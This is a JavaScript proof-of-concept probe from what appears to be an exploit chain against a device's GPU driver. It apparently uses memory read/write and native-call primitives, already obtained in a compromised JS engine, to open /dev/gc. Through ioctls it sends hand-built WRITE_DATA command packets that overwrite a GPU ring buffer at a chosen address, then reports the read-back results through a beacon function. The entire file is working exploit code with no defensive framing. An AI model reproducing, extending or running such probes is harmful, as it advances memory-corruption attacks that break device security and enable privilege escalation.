// probe322 — test WRITE_DATA against a VA we have already proven mapped and
// populated: queue0 ring[0] = 0xc0023f00 (read by TC in probe314).
// Read-before, write 0xdeadbeef, flush, close, read-after.
//   before=0xc0023f00, after=0xdeadbeef -> write lands at the GPU VA
//   after=0xc0023f00                     -> write did not land / cache stale
//   async crash                          -> the write faults on this VA
// Note: this overwrites the ring's first packet; the CP read pointer is past it
// and the ring (2 MiB) is rewritten when it wraps, so it is expendable.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x00044000, VA_HI = 0x000000f8; // 0xf800044000 ring[0]
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let fr0 = -2, before = 0, wfr = -2, f1 = -2, closer = -2, fr1 = -2, after = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // TC/L2 src -> register dst
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0023700); // WRITE_DATA count=2 (4 dwords)
  write32(F + 0x08, 0x00100500); // dst_sel=5 memory | WR_CONFIRM
  write32(F + 0x0c, VA_LO);
  write32(F + 0x10, VA_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    copyframe();
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  writeframe();
  const calls = [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  copyframe();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { fr0 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  closer = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  fr1 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P322', `fd=${fd}|copy0=${fr0}|before=${h(before)}|write=${wfr}|flush=${f1}|close=${closer}|copy1=${fr1}|after=${h(after)}|e${e}`);
}
